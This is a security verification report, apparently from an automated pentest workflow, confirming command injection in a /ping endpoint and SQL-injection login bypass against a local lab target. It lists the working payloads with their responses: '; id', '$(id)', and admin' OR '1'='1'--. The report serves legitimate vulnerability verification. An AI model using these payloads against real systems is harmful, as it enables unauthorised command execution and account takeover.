# Verification Report 2

Independent reproduction and verification of two candidate findings against the
live in-scope target `http://127.0.0.1:18080`.

Method: executable Go tests (net/http, Go stdlib) in `./poc/`, run with
`go test -v ./poc/` (PASS). Raw request/response captures were written to
`./evidence/`. Only benign, non-destructive payloads were used (`id` and
authentication-bypass probes); no persistence and no denial of service.

## 1. fnd_7e157605 - OS command injection in /ping?host

- Status: **VERIFIED** (`executed_live`)
- Severity: critical (CWE-78)
- Test: `./poc/cmdi_test.go` - `TestCommandInjectionPing`
- Test run: `go test -v ./poc/` -> PASS (exit 0)
- Evidence:
  - `./evidence/cmdi_baseline.request.txt` / `.response.txt`
  - `./evidence/cmdi_semicolon_id.request.txt` / `.response.txt`
  - `./evidence/cmdi_subshell_id.request.txt` / `.response.txt`

Result:

| Payload | Response body |
| --- | --- |
| `host=127.0.0.1` (baseline) | `127.0.0.1` |
| `host=127.0.0.1; id` | `127.0.0.1` + `uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)` |
| `host=$(id)` | `uid=65534(nobody) gid=65534(nogroup) groups=65534(nogroup)` |

The semicolon and subshell payloads both execute the benign `id` command,
proving OS command execution. **Reproduced.**

## 2. fnd_01a31a77 - SQL injection / authentication bypass in POST /login

- Status: **VERIFIED** (`executed_live`)
- Severity: high (CWE-89)
- Test: `./poc/sqli_test.go` - `TestSQLInjectionLoginBypass`
- Test run: `go test -v ./poc/` -> PASS (exit 0)
- Evidence:
  - `./evidence/sqli_login_admin.request.txt` / `.response.txt`
  - `./evidence/sqli_login_bad.request.txt` / `.response.txt`
  - `./evidence/sqli_login_or_true.request.txt` / `.response.txt`
  - `./evidence/sqli_login_comment.request.txt` / `.response.txt`

Result:

| Credentials | Response |
| --- | --- |
| `admin` / `admin` (baseline) | `Welcome, admin (admin).` |
| `foo` / `bar` (baseline) | `Invalid credentials.` |
| `admin' OR '1'='1'--` / `anything` | `Welcome, admin (admin).` |
| `admin'--` / `anything` | `Welcome, admin (admin).` |

Both payloads authenticate as `admin` with an arbitrary/incorrect password,
proving authentication bypass via SQL injection. **Reproduced.**

## Notes / constraints

- Target: `http://127.0.0.1:18080` (override with `TARGET` env var).
- No container was required: the target is live on host loopback and the
  bundled `go` toolchain reaches it directly.
- Payloads are strictly non-destructive and proof-of-concept only.

